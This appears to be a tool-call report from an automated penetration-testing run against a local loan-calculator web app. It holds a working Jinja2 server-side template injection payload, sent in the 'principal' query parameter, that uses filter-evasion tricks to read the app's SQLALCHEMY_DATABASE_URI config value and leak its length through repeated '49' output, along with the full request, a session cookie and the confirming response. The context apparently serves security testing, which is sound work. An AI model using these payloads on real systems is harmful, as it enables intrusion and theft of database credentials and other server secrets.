# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-19
- **Identifier**: uri_value_length_count
- **Call ID**: 3JDYGdz6y1EQNCDWhXpbbPwErDV

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
keyword: loan_principal
method: GET
query-params: principal={%set u='%c'%95%}{%set val='%(' ~ 'SQLALCHEMY' ~ u ~ 'DATABASE' ~ u ~ 'URI)s' % config%}{%for c in val%}{%print(7*7)%}{%endfor%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (504 bytes):
GET /total_loan_payments?principal=%7B%25set+u%3D%27%25c%27%2595%25%7D%7B%25set+val%3D%27%25%28%27+~+%27SQLALCHEMY%27+~+u+~+%27DATABASE%27+~+u+~+%27URI%29s%27+%25+config%25%7D%7B%25for+c+in+val%25%7D%7B%25print%287%2A7%29%25%7D%7B%25endfor%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 178ns, connect: 529.806µs, server: 5.228916ms, total: 6.160919ms
[info] response: HTTP/1.1 200 OK (body size: 185)
[info] response packet [size:428] saved to /home/djx/yakit-projects/temp/http-response-1809035130.txt
[info] response packet (428 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 07:10:11 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 185


        { "loan_principal": "494949494949494949494949494949494949494949494949494949" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
        
[info] searching keyword pattern: loan_principal
[info] keyword match:
   9 | Content-Length: 185
  10 | 
  11 | 
  12 >         { "loan_principal": "494949494949494949494949494949494949494949494949494949" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
                   ^~~~~~~~~~~~~~~                                                                                                                                                    
  13 |         

``````````

## STDERR

(empty)
